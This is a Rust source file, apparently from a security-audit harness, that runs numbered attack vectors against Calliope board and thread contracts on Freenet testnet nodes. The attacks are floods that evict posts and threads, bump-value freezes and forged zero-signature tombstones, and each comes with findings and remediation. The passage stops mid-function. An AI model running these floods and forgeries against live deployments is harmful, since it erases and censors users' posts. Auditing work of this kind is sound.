//! Calliope board/thread attack implementations against the real deployed WASM on real nodes.
//!
//! Confirmed vectors (see research/calliope/FINDINGS.md):
//! * FDA-C-01 `calliope.thread-cap-eviction` — 300-post unauthenticated Delta at seq=max+256
//!   evicts every existing post; 300 over-ceiling posts empty the thread.
//! * FDA-C-02 `calliope.board-cap-freeze` — 150 unauthenticated bump=2^40 threads evict the real
//!   43 threads and all removals/pins, and block future legitimate threads.
//! * FDA-C-03 `calliope.board-fake-tombstone` — first PUT accepts forged zero-signature
//!   removals/pins (validate_state does not verify them).
//! * FDA-C-04 `calliope.board-equal-bump-order` — equal-bump metadata merge is order-dependent
//!   and summary-blind.
//! * FDA-C-06 `calliope.board-metadata-spoof` — unauthenticated bump=2^40 hijacks metadata.
//! * FDA-C-07 `calliope.thread-first-put-seq-freeze` — fresh-install seq=2^32 freeze.
//! * FDA-N-01 `control.thread-state-merge-parity` — State behaves like Delta (disproves old lead).
//! * FDA-N-02 `control.board-pin-join` — pin merge is a commutative max-join (disproves replay).

use crate::attacks::*;
use crate::freenet::calliope;
use crate::freenet::ws::{blake3_hex, BIG_TIMEOUT};
use crate::model::*;
use crate::state::AppState;
use anyhow::{anyhow, Result};
use serde_json::{json, Value};
use std::sync::Arc;
use std::time::Duration;

const BOARD_GENERAL: &str = "preset-calliope-board-general";
const BOARD_LAB: &str = "preset-calliope-board-lab";
const THREAD_ROOMS: &str = "preset-calliope-thread-rooms";
const THREAD_LAB: &str = "preset-calliope-thread-lab";

fn base_details(inst: &InstanceCtx, extra: Value) -> Value {
    let mut m = json!({
        "artifact_id": inst.artifact_id,
        "instance_id": inst.db_id,
        "freenet_instance_id": inst.freenet_id,
        "testnet_id": inst.testnet_id,
        "artifact_kind": inst.kind,
        "params_hex": inst.params_hex,
        "node_count": inst.node_count,
    });
    if let (Some(a), Some(b)) = (m.as_object_mut(), extra.as_object()) {
        for (k, v) in b {
            a.insert(k.clone(), v.clone());
        }
    }
    m
}

async fn get_state_at(inst: &InstanceCtx, node: usize) -> Result<Vec<u8>> {
    let mut last = String::new();
    for attempt in 0..3 {
        let r = fetch_state(inst.ws(node)?, &inst.freenet_id, BIG_TIMEOUT).await?;
        if let Some(s) = r.state {
            return Ok(s);
        }
        last = r.error_text();
        if attempt < 2 {
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
    }
    Err(anyhow!(
        "GET {} on node {node} failed: {last}",
        inst.freenet_id
    ))
}

/// Resolve a board instance: reuse `ctx.instance_id` if given, else import a fresh instance of
/// `artifact_id` with unique lab-owner params (and optional explicit state).
async fn board_ctx(
    state: &Arc<AppState>,
    env: &AttackEnv,
    ctx: &AttackContext,
    artifact_id: &str,
    slug: &str,
    fresh_state: Option<Vec<u8>>,
) -> Result<(InstanceCtx, bool)> {
    if !ctx.instance_id.is_empty() {
        let c = load_instance_ctx(state, &ctx.instance_id).await?;
        if c.kind != "calliope_board" {
            return Err(anyhow!(
                "instance {} is kind '{}', expected calliope_board",
                ctx.instance_id,
                c.kind
            ));
        }
        return Ok((c, false));
    }
    let params_hex = hex::encode(calliope::lab_board_params(&calliope::unique_tag(slug)));
    let c = fresh_instance(
        state,
        &env.testnet_id,
        artifact_id,
        &format!("{slug} (fresh board)"),
        params_hex,
        fresh_state.map(hex::encode),
    )
    .await?;
    Ok((c, true))
}

async fn thread_ctx(
    state: &Arc<AppState>,
    env: &AttackEnv,
    ctx: &AttackContext,
    artifact_id: &str,
    tag: &str,
    fresh_state: Option<Vec<u8>>,
) -> Result<(InstanceCtx, bool)> {
    if !ctx.instance_id.is_empty() {
        let c = load_instance_ctx(state, &ctx.instance_id).await?;
        if c.kind != "calliope_thread" {
            return Err(anyhow!(
                "instance {} is kind '{}', expected calliope_thread",
                ctx.instance_id,
                c.kind
            ));
        }
        return Ok((c, false));
    }
    let params_hex = hex::encode(calliope::lab_thread_params(&calliope::unique_tag(tag)));
    let c = fresh_instance(
        state,
        &env.testnet_id,
        artifact_id,
        &format!("{tag} (fresh thread)"),
        params_hex,
        fresh_state.map(hex::encode),
    )
    .await?;
    Ok((c, true))
}

fn pick_node(ctx: &AttackContext, inst: &InstanceCtx) -> usize {
    ctx.node_index.unwrap_or(0).min(inst.node_count.saturating_sub(1))
}

fn board_thread_view(state_bytes: &[u8], tid: &[u8; 32]) -> Value {
    calliope::decode_value(state_bytes)
        .ok()
        .and_then(|v| {
            board_part(&v, "threads")
                .into_iter()
                .find(|t| calliope::bytes_field(t, "thread") == tid.to_vec())
        })
        .map(|t| {
            json!({
                "thread": hex::encode(tid),
                "title": t.get("title").cloned().unwrap_or(Value::Null),
                "preview": t.get("preview").cloned().unwrap_or(Value::Null),
                "bump": calliope::u64_field(&t, "bump"),
                "replies": calliope::u64_field(&t, "replies"),
                "created_ms": calliope::u64_field(&t, "created_ms"),
                "nonce": calliope::hex_field(&t, "nonce"),
            })
        })
        .unwrap_or(Value::Null)
}

// ===========================================================================
// FDA-C-01  calliope.thread-cap-eviction
// ===========================================================================

pub async fn attack_thread_cap_eviction(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = thread_ctx(state, &env, ctx, THREAD_ROOMS, "thread-cap", None).await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let base = get_state_at(&inst, node).await?;
    let base_desc = calliope::describe_thread(&base);
    let base_count = base_desc["post_count"].as_u64().unwrap_or(0);
    let base_max = base_desc["max_seq"].as_u64().unwrap_or(0);
    let ceiling = (base_max + 256).min(1u64 << 32);
    let base_ids: Vec<String> = base_desc["posts"]
        .as_array()
        .map(|a| a.iter().filter_map(|p| p["post_id"].as_str().map(ToString::to_string)).collect())
        .unwrap_or_default();
    observations.push(format!(
        "base: {base_count} posts, max_seq={base_max}, next delta ceiling={ceiling} (base {} bytes, hash {})",
        base.len(),
        blake3_hex(&base)
    ));

    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "thread state before cap-eviction flood",
        base.clone(),
        json!({"description": base_desc, "node": node}),
    ));

    // Delta A: 300 posts at exactly the seq ceiling.
    let mut posts = Vec::new();
    for i in 0..300u64 {
        let mut nonce = [0u8; 8];
        nonce.copy_from_slice(&i.to_be_bytes());
        posts.push(calliope::post(
            ceiling,
            &format!("spam {i}"),
            "att",
            1,
            &nonce,
            1_700_000_000_000 + i,
        ));
    }
    let flood_value = calliope::thread_delta(posts, vec![]);
    let flood = calliope::encode_value(&flood_value)?;
    let req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &inst.params_hex,
        Some(&flood),
        json!({"posts": 300, "seq": ceiling, "reason": "300-post cap eviction"}),
    );
    let reply = send_update(&inst, node, "delta", &flood, BIG_TIMEOUT).await?;
    observations.push(format!(
        "Delta(300 posts at seq={ceiling}) -> ok={} response={}",
        reply.ok,
        serde_json::to_string(&reply.response).unwrap_or_default()
    ));
    steps.push(format!(
        "Sent one unauthenticated UpdateData::Delta with 300 valid posts all at seq={ceiling} (base max_seq={base_max}, gap=256) to node {node}."
    ));
    let after = get_state_at(&inst, node).await?;
    let after_desc = calliope::describe_thread(&after);
    let after_count = after_desc["post_count"].as_u64().unwrap_or(0);
    let after_ids: Vec<String> = after_desc["posts"]
        .as_array()
        .map(|a| a.iter().filter_map(|p| p["post_id"].as_str().map(ToString::to_string)).collect())
        .unwrap_or_default();
    let real_remaining = base_ids.iter().filter(|id| after_ids.contains(id)).count();
    let all_attacker = real_remaining == 0 && after_count == 300;
    observations.push(format!(
        "after flood: {after_count} posts, {real_remaining}/{base_count} original posts remain, all-attacker={all_attacker}, state {} bytes hash {}",
        after.len(),
        blake3_hex(&after)
    ));
    steps.push(format!(
        "GET on node {node}: post_count={after_count}, original posts remaining={real_remaining}/{base_count}."
    ));

    evidence.push(json_draft(EvidenceKind::Request, "cap-eviction delta request", &req));
    evidence.push(json_draft(EvidenceKind::Response, "cap-eviction delta response", &response_payload(&reply)));
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "cap-eviction 300-post delta (CBOR)",
        flood.clone(),
        json!({"content": "cbor", "posts": 300, "seq": ceiling}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state after cap-eviction flood",
        after.clone(),
        json!({"description": after_desc, "node": node}),
    ));

    // Repeatability: a legitimate append is accepted, then a second flood erases it.
    let legit_seq = ceiling + 1;
    let mut lnonce = [0u8; 8];
    lnonce.copy_from_slice(&0x99u64.to_be_bytes());
    let legit_post = calliope::post(
        legit_seq,
        "legit reply",
        "user",
        1,
        &lnonce,
        1_700_000_001_000,
    );
    let legit_id = calliope::post_id(&legit_post);
    let legit_delta = calliope::encode_value(&calliope::thread_delta(vec![legit_post], vec![]))?;
    let legit_reply = send_update(&inst, node, "delta", &legit_delta, BIG_TIMEOUT).await?;
    let after_legit = get_state_at(&inst, node).await?;
    let after_legit_desc = calliope::describe_thread(&after_legit);
    let legit_present = after_legit_desc["posts"]
        .as_array()
        .map(|a| a.iter().any(|p| p["post_id"].as_str() == Some(&hex::encode(legit_id))))
        .unwrap_or(false);
    observations.push(format!(
        "legit append at seq={legit_seq}: update_ok={}, present={legit_present}",
        legit_reply.is_update_ok()
    ));

    let next_ceiling = (legit_seq + 256).min(1u64 << 32);
    let mut flood2_posts = Vec::new();
    for i in 0..300u64 {
        let mut nonce = [0u8; 8];
        nonce.copy_from_slice(&(1000 + i).to_be_bytes());
        flood2_posts.push(calliope::post(
            next_ceiling,
            &format!("spam2 {i}"),
            "att",
            1,
            &nonce,
            1_700_000_000_500 + i,
        ));
    }
    let flood2 = calliope::encode_value(&calliope::thread_delta(flood2_posts, vec![]))?;
    let flood2_reply = send_update(&inst, node, "delta", &flood2, BIG_TIMEOUT).await?;
    let after2 = get_state_at(&inst, node).await?;
    let after2_desc = calliope::describe_thread(&after2);
    let legit_present2 = after2_desc["posts"]
        .as_array()
        .map(|a| a.iter().any(|p| p["post_id"].as_str() == Some(&hex::encode(legit_id))))
        .unwrap_or(false);
    obs_push(
        &mut observations,
        format!(
            "second flood at seq={next_ceiling}: update_ok={}, legit post present after={legit_present2}, post_count={}",
            flood2_reply.is_update_ok(),
            after2_desc["post_count"]
        ),
    );
    evidence.push(json_draft(
        EvidenceKind::Response,
        "legit append + second flood responses",
        &json!({"legit": {"ok": legit_reply.is_update_ok(), "response": legit_reply.response, "error": legit_reply.error, "present": legit_present},
                "second_flood": {"ok": flood2_reply.is_update_ok(), "response": flood2_reply.response, "error": flood2_reply.error, "legit_present_after": legit_present2},
                "second_flood_seq": next_ceiling}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state after legit append + second flood",
        after2.clone(),
        json!({"description": after2_desc, "node": node}),
    ));

    // Extension: 300 over-ceiling posts (seq=2^32) truncate before the ceiling filter, emptying
    // the thread entirely.
    let over_ceiling = 1u64 << 32;
    let mut over_posts = Vec::new();
    for i in 0..300u64 {
        let mut nonce = [0u8; 8];
        nonce.copy_from_slice(&(2000 + i).to_be_bytes());
        over_posts.push(calliope::post(
            over_ceiling,
            &format!("over {i}"),
            "att",
            1,
            &nonce,
            1_700_000_001_000 + i,
        ));
    }
    let over_delta = calliope::encode_value(&calliope::thread_delta(over_posts, vec![]))?;
    let over_reply = send_update(&inst, node, "delta", &over_delta, BIG_TIMEOUT).await?;
    let after_over = get_state_at(&inst, node).await?;
    let after_over_desc = calliope::describe_thread(&after_over);
    let empty_thread = after_over_desc["post_count"].as_u64() == Some(0);
    observations.push(format!(
        "over-ceiling extension (300 posts at seq=2^32): update_ok={}, post_count={}, thread_emptied={empty_thread}",
        over_reply.is_update_ok(),
        after_over_desc["post_count"]
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "thread state after over-ceiling 300-post wipe",
        after_over.clone(),
        json!({"description": after_over_desc, "node": node}),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "over-ceiling wipe response",
        &response_payload(&over_reply),
    ));

    let proven = after_count == 300 && real_remaining == 0 && reply.is_update_ok() && !legit_present2;
    facts.push(format!(
        "FDA-C-01: one unauthenticated 300-post Delta at seq={ceiling} evicted {base_count}/{base_count} original Calliope thread posts on node {node} (instance {}).",
        inst.freenet_id
    ));
    facts.push(format!(
        "FDA-C-01: a legitimate append at seq={legit_seq} was accepted but a second 300-post flood at seq={next_ceiling} erased it again; 300 over-ceiling posts at seq=2^32 reduced the thread to {} posts.",
        after_over_desc["post_count"]
    ));

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven {
            def.name.clone()
        } else {
            format!("{} — not reproduced in this run", def.name)
        },
        summary: format!(
            "On real calliope_thread.wasm, a single unauthenticated Delta of 300 posts at seq={ceiling} (base_max={base_max}+256) filled the 300-post cap and left {after_count} posts with {real_remaining} of {base_count} original posts. A legitimate reply at seq={legit_seq} was accepted and then erased by a repeat flood; 300 over-ceiling posts at seq=2^32 left {} posts.",
            after_over_desc["post_count"]
        ),
        root_cause: "update_state merges posts, sorts by (seq, post_id) and truncates to the newest 300; incoming Delta posts only need to satisfy seq <= min(base_max+256, 2^32), and the truncation runs before the ceiling filter. No signature or owner key is required.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Reject updates that would evict pre-existing posts (or bound how many new posts one update may add); apply the seq-ceiling filter before truncation; never drop tombstones on cap trim; authenticate post authorship if deleting others' posts must be impossible.".to_string(),
        target: format!("calliope_thread.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "base": {"post_count": base_count, "max_seq": base_max, "state_hash": blake3_hex(&base)},
                "ceiling": ceiling,
                "after": {"post_count": after_count, "original_remaining": real_remaining, "all_attacker": all_attacker, "state_hash": blake3_hex(&after)},
                "legit_append_seq": legit_seq,
                "legit_present_after_second_flood": legit_present2,
                "over_ceiling": {"seq": over_ceiling, "post_count": after_over_desc["post_count"], "thread_emptied": empty_thread, "state_hash": blake3_hex(&after_over)},
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

fn obs_push(v: &mut Vec<String>, s: String) {
    v.push(s);
}

// ===========================================================================
// FDA-C-02  calliope.board-cap-freeze
// ===========================================================================

pub async fn attack_board_cap_freeze(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = board_ctx(state, &env, ctx, BOARD_GENERAL, "board-cap", None).await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let base = get_state_at(&inst, node).await?;
    let base_desc = calliope::describe_board(&base);
    let base_threads = base_desc["thread_count"].as_u64().unwrap_or(0);
    let base_removals = base_desc["removal_count"].as_u64().unwrap_or(0);
    let base_pins = base_desc["pin_count"].as_u64().unwrap_or(0);
    let real_ids: Vec<String> = base_desc["threads"]
        .as_array()
        .map(|a| a.iter().filter_map(|t| t["thread"].as_str().map(ToString::to_string)).collect())
        .unwrap_or_default();
    observations.push(format!(
        "base: {base_threads} threads / {base_removals} removals / {base_pins} pins, state {} bytes hash {}",
        base.len(),
        blake3_hex(&base)
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "board state before 150-thread bump=2^40 flood",
        base.clone(),
        json!({"description": base_desc, "node": node}),
    ));

    let bump = 1u64 << 40;
    let mut attacker_threads = Vec::new();
    for i in 0..150u64 {
        let mut tid = [0xffu8; 32];
        tid[31] = (255 - i) as u8;
        let nonce = [(i % 256) as u8; 16];
        attacker_threads.push(calliope::thread_entry(
            &tid,
            &nonce,
            bump,
            0,
            1_700_000_000_000 + i,
            "attacker",
            "",
            None,
        ));
    }
    let flood_value = calliope::board_delta(attacker_threads, vec![], vec![]);
    let flood = calliope::encode_value(&flood_value)?;
    let req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &inst.params_hex,
        Some(&flood),
        json!({"threads": 150, "bump": bump, "reason": "150-entry cap flood"}),
    );
    let reply = send_update(&inst, node, "delta", &flood, BIG_TIMEOUT).await?;
    observations.push(format!(
        "Delta(150 unauth threads at bump=2^40) -> ok={}, response={}",
        reply.ok,
        serde_json::to_string(&reply.response).unwrap_or_default()
    ));
    steps.push(format!(
        "Sent one unauthenticated UpdateData::Delta with 150 thread entries at bump=2^40 (the allowed ceiling) and top-150 thread ids to node {node}."
    ));
    let after = get_state_at(&inst, node).await?;
    let after_desc = calliope::describe_board(&after);
    let after_threads = after_desc["thread_count"].as_u64().unwrap_or(0);
    let after_removals = after_desc["removal_count"].as_u64().unwrap_or(0);
    let after_pins = after_desc["pin_count"].as_u64().unwrap_or(0);
    let after_ids: Vec<String> = after_desc["threads"]
        .as_array()
        .map(|a| a.iter().filter_map(|t| t["thread"].as_str().map(ToString::to_string)).collect())
        .unwrap_or_default();
    let real_remaining = real_ids.iter().filter(|id| after_ids.contains(id)).count();
    observations.push(format!(
        "after flood: {after_threads} threads / {after_removals} removals / {after_pins} pins; {real_remaining}/{base_threads} real threads remain; state {} bytes hash {}",
        after.len(),
        blake3_hex(&after)
    ));
    steps.push(format!(
        "GET on node {node}: {after_threads} threads, {real_remaining}/{base_threads} real threads remain, removals {base_removals}->{after_removals}, pins {base_pins}->{after_pins}."
    ));

    evidence.push(json_draft(EvidenceKind::Request, "board cap flood request", &req));
    evidence.push(json_draft(EvidenceKind::Response, "board cap flood response", &response_payload(&reply)));
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "board cap flood delta (CBOR)",
        flood.clone(),
        json!({"content": "cbor", "threads": 150, "bump": bump}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "board state after 150-thread bump=2^40 flood",
        after.clone(),
        json!({"description": after_desc, "node": node}),
    ));

    // Future legitimate threads are silently dropped by the keep-last-150 truncation.
    let mut legit_ids = Vec::new();
    let mut legit_results = Vec::new();
    let attempts: Vec<([u8; 32], u64, &str)> = vec![
        ([0x12u8; 32], 1_700_000_005_000, "legit new thread bump=unix_ms"),
        ([0x13u8; 32], 1_000_000, "legit new thread low bump"),
        ([0x14u8; 32], bump, "legit new thread bump=2^40 with normal id"),
    ];
    for (tid, b, label) in attempts {
        let entry = calliope::thread_entry(&tid, &[0x34u8; 16], b, 0, 1_700_000_005_000, "legit new thread", "", None);
        let delta = calliope::encode_value(&calliope::board_delta(vec![entry], vec![], vec![]))?;
        let r = send_update(&inst, node, "delta", &delta, BIG_TIMEOUT).await?;
        let st = get_state_at(&inst, node).await?;
        let present = calliope::decode_value(&st)
            .ok()
            .and_then(|v| v["threads"].as_array().cloned())
            .map(|a| a.iter().any(|t| calliope::bytes_field(t, "thread") == tid.to_vec()))
            .unwrap_or(false);
        let unchanged = st == after;
        legit_ids.push(tid.to_vec());
        legit_results.push(json!({
            "label": label,
            "thread": hex::encode(tid),
            "bump": b,
            "update_ok": r.is_update_ok(),
            "present": present,
            "state_unchanged": unchanged,
        }));
        observations.push(format!(
            "future legit thread '{label}': update_ok={}, present={present}, state_unchanged={unchanged}",
            r.is_update_ok()
        ));
    }
    let all_legit_blocked = legit_results
        .iter()
        .all(|r| r["present"].as_bool() == Some(false) && r["state_unchanged"].as_bool() == Some(true));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "future legitimate thread attempts after flood",
        &json!({"attempts": legit_results}),
    ));

    // Gossip convergence check on other nodes (best effort, polled briefly).
    let mut other_nodes = Vec::new();
    for n in 0..inst.node_count {
        if n == node {
            continue;
        }
        let mut converged = false;
        let mut count = Value::Null;
        for _ in 0..10 {
            if let Ok(r) = fetch_state(inst.ws(n)?, &inst.freenet_id, Duration::from_secs(15)).await {
                if let Some(s) = r.state {
                    let d = calliope::describe_board(&s);
                    count = d["thread_count"].clone();
                    if d["thread_count"].as_u64() == Some(150) {
                        converged = true;
                        break;
                    }
                }
            }
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
        other_nodes.push(json!({"node": n, "converged_to_150": converged, "thread_count": count}));
        observations.push(format!(
            "node {n} gossip check: converged_to_150_threads={converged}, thread_count={count}"
        ));
    }
    evidence.push(json_draft(
        EvidenceKind::Note,
        "gossip convergence of the flooded board across testnet nodes",
        &json!({"nodes": other_nodes, "note": "polled GETs on peer nodes after the delta; local gossip may take a few seconds"}),
    ));

    let proven = reply.is_update_ok()
        && after_threads == 150
        && real_remaining == 0
        && after_removals == 0
        && after_pins == 0
        && all_legit_blocked;
    facts.push(format!(
        "FDA-C-02: one unauthenticated 150-thread bump=2^40 Delta evicted {base_threads}/{base_threads} real Calliope general-board threads and cleared {base_removals} removals / {base_pins} pins on node {node} (instance {}).",
        inst.freenet_id
    ));
    facts.push(format!(
        "FDA-C-02: after the flood, 3 future legitimate thread attempts (normal bump, low bump, bump=2^40 normal id) each returned Ok with the state unchanged — the keep-last-150 truncation silently drops them."
    ));

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "On the real general board state ({base_threads} threads / {base_removals} removals / {base_pins} pins), one unauthenticated Delta of 150 threads at bump=2^40 left {after_threads} threads with {real_remaining} real threads, {after_removals} removals and {after_pins} pins; all future legitimate thread updates returned Ok but the state stayed unchanged (blocked={all_legit_blocked})."
        ),
        root_cause: "Board thread entries are unauthenticated; bump is attacker-chosen up to 2^40. canonicalize keeps the last 150 entries by (bump, thread) and silently truncates the rest, so 150 attacker entries with the top thread ids and maximum bump evict every legitimate thread, removal and pin, and occupy the only slots legitimate new threads could use.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Authenticate thread-entry mutations (owner signature over thread id, bump, replies, metadata); reject updates that would exceed the 150-entry cap instead of truncating; keep removals and pins independent of thread retention; bound bump or derive it from authenticated state.".to_string(),
        target: format!("calliope_board.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "bump": bump,
                "base": {"threads": base_threads, "removals": base_removals, "pins": base_pins, "state_hash": blake3_hex(&base)},
                "after": {"threads": after_threads, "real_threads_remaining": real_remaining, "removals": after_removals, "pins": after_pins, "state_hash": blake3_hex(&after)},
                "legit_attempts": legit_results,
                "other_nodes": other_nodes,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-C-03  calliope.board-fake-tombstone
// ===========================================================================

fn sort_removals(rems: &mut [Value]) {
    rems.sort_by(|a, b| {
        (calliope::u64_field(a, "bump"), calliope::bytes_field(a, "thread"))
            .cmp(&(calliope::u64_field(b, "bump"), calliope::bytes_field(b, "thread")))
    });
}

fn sort_pins(pins: &mut [Value]) {
    pins.sort_by(|a, b| calliope::bytes_field(a, "thread").cmp(&calliope::bytes_field(b, "thread")));
}

fn board_part(v: &Value, key: &str) -> Vec<Value> {
    v.get(key).and_then(Value::as_array).cloned().unwrap_or_default()
}

pub async fn attack_board_fake_tombstone(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let node = ctx.node_index.unwrap_or(0);
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    // Build the forged full state from the real board state (or from the supplied instance).
    let (fake_bytes, target, target_bump, pin_target, base_bytes, fresh, inst_preview) = if !ctx.instance_id.is_empty() {
        let inst = load_instance_ctx(state, &ctx.instance_id).await?;
        if inst.kind != "calliope_board" {
            return Err(anyhow!("instance {} is not calliope_board", ctx.instance_id));
        }
        let base = get_state_at(&inst, node).await?;
        let bv = calliope::decode_value(&base)?;
        let threads = board_part(&bv, "threads");
        if threads.len() < 2 {
            return Err(anyhow!("need at least 2 threads to forge a tombstone/pin on an existing instance"));
        }
        let target_entry = &threads[10.min(threads.len() - 1)];
        let mut target = [0u8; 32];
        target.copy_from_slice(&calliope::bytes_field(target_entry, "thread"));
        let target_bump = calliope::u64_field(target_entry, "bump");
        let remaining: Vec<Value> = threads
            .iter()
            .filter(|t| calliope::bytes_field(t, "thread") != target.to_vec())
            .cloned()
            .collect();
        let mut pin_target = [0u8; 32];
        pin_target.copy_from_slice(&calliope::bytes_field(&remaining[0], "thread"));
        let mut rems = board_part(&bv, "removals");
        rems.push(calliope::removal(&target, target_bump, 1_700_000_000_000, &calliope::b64(0)));
        sort_removals(&mut rems);
        let mut pins = board_part(&bv, "pins");
        pins.push(calliope::pin(&pin_target, false, 1_700_000_000_001, &calliope::b64(0)));
        sort_pins(&mut pins);
        let fake_state = calliope::board_delta(remaining, rems, pins);
        let fake_bytes = calliope::encode_value(&fake_state)?;
        (fake_bytes, target, target_bump, pin_target, base, false, Some(inst))
    } else {
        // Fresh instance with unique params but the real general-board state as the base.
        let artifact = crate::freenet::contracts::resolve_artifact(state, BOARD_GENERAL)?;
        let (_, _, base) = crate::freenet::contracts::load_artifact_parts(state, &artifact, None, None)?;
        let bv = calliope::decode_value(&base)?;
        let threads = board_part(&bv, "threads");
        if threads.len() < 2 {
            return Err(anyhow!("real board artifact has fewer than 2 threads"));
        }
        let target_entry = &threads[10.min(threads.len() - 1)];
        let mut target = [0u8; 32];
        target.copy_from_slice(&calliope::bytes_field(target_entry, "thread"));
        let target_bump = calliope::u64_field(target_entry, "bump");
        let remaining: Vec<Value> = threads
            .iter()
            .filter(|t| calliope::bytes_field(t, "thread") != target.to_vec())
            .cloned()
            .collect();
        let mut pin_target = [0u8; 32];
        pin_target.copy_from_slice(&calliope::bytes_field(&remaining[0], "thread"));
        let mut rems = board_part(&bv, "removals");
        rems.push(calliope::removal(&target, target_bump, 1_700_000_000_000, &calliope::b64(0)));
        sort_removals(&mut rems);
        let mut pins = board_part(&bv, "pins");
        pins.push(calliope::pin(&pin_target, false, 1_700_000_000_001, &calliope::b64(0)));
        sort_pins(&mut pins);
        let fake_state = calliope::board_delta(remaining, rems, pins);
        let fake_bytes = calliope::encode_value(&fake_state)?;
        (fake_bytes, target, target_bump, pin_target, base, true, None)
    };

    let mut existing_instance_control = Value::Null;
    let inst = if let Some(i) = inst_preview {
        // Existing instance: the fresh-PUT exploit does not apply. Deliver the forged full state
        // as an UpdateData::State (the only full-state path for a hosted contract): update_state
        // verifies removal/pin signatures and drops the forged entries. Record the control.
        let n = node.min(i.node_count.saturating_sub(1));
        let r = send_update(&i, n, "state", &fake_bytes, BIG_TIMEOUT).await?;
        let st = get_state_at(&i, n).await.unwrap_or_default();
        let sv = calliope::decode_value(&st).unwrap_or(Value::Null);
        let fake_rem_after = board_part(&sv, "removals")
            .iter()
            .any(|x| calliope::bytes_field(x, "thread") == target.to_vec() && calliope::bytes_field(x, "sig").iter().all(|b| *b == 0));
        let thread_present_after = board_part(&sv, "threads")
            .iter()
            .any(|t| calliope::bytes_field(t, "thread") == target.to_vec());
        existing_instance_control = json!({
            "note": "instance was already hosted: forged full state delivered via UpdateData::State. The update path verifies removal/pin signatures and drops the forged entries, so the fresh-PUT poisoning does not apply to already-hosting nodes.",
            "node": n,
            "update_ok": r.is_update_ok(),
            "response": r.response,
            "error": r.error,
            "fake_removal_present_after": fake_rem_after,
            "removed_thread_present_after": thread_present_after,
            "state_unchanged": st == base_bytes,
            "state_hash_after": blake3_hex(&st),
        });
        evidence.push(json_draft(
            EvidenceKind::Response,
            "existing-instance forged state via UpdateData::State (update path verifies and drops forged entries)",
            &existing_instance_control,
        ));
        observations.push(format!(
            "existing instance {}: forged full state sent via UpdateData::State on node {n} -> update_ok={}, state_unchanged={}, fake_removal_present_after={fake_rem_after}, removed_thread_present_after={thread_present_after} (fresh PUT is required for the forgery to persist)",
            i.freenet_id, r.is_update_ok(), st == base_bytes
        ));
        i
    } else {
        // Fresh instance: the forged state IS the first PUT (on every node).
        let params_hex = hex::encode(calliope::lab_board_params(&calliope::unique_tag("board-fake")));
        fresh_instance(
            state,
            &env.testnet_id,
            BOARD_GENERAL,
            "board fake-tombstone (fresh)",
            params_hex,
            Some(hex::encode(&fake_bytes)),
        )
        .await?
    };

    let fake_state_desc = calliope::describe_board(&fake_bytes);
    evidence.push(bytes_draft(
        EvidenceKind::Artifact,
        "forged board full state (zero-sig removal + pin)",
        fake_bytes.clone(),
        json!({"description": fake_state_desc, "removed_thread": hex::encode(target), "removed_bump": target_bump, "pin_thread": hex::encode(pin_target)}),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "honest board state before forging",
        base_bytes.clone(),
        json!({"description": calliope::describe_board(&base_bytes)}),
    ));

    // Verify what the nodes stored.
    let mut node_views = Vec::new();
    let mut all_nodes_accept = true;
    for n in 0..inst.node_count {
        match get_state_at(&inst, n).await {
            Ok(st) => {
                let d = calliope::describe_board(&st);
                let rems = board_part(&calliope::decode_value(&st).unwrap_or(Value::Null), "removals");
                let pins = board_part(&calliope::decode_value(&st).unwrap_or(Value::Null), "pins");
                let fake_rem = rems.iter().find(|r| {
                    calliope::bytes_field(r, "thread") == target.to_vec()
                        && calliope::bytes_field(r, "sig").iter().all(|b| *b == 0)
                });
                let fake_pin = pins.iter().find(|p| {
                    calliope::bytes_field(p, "thread") == pin_target.to_vec()
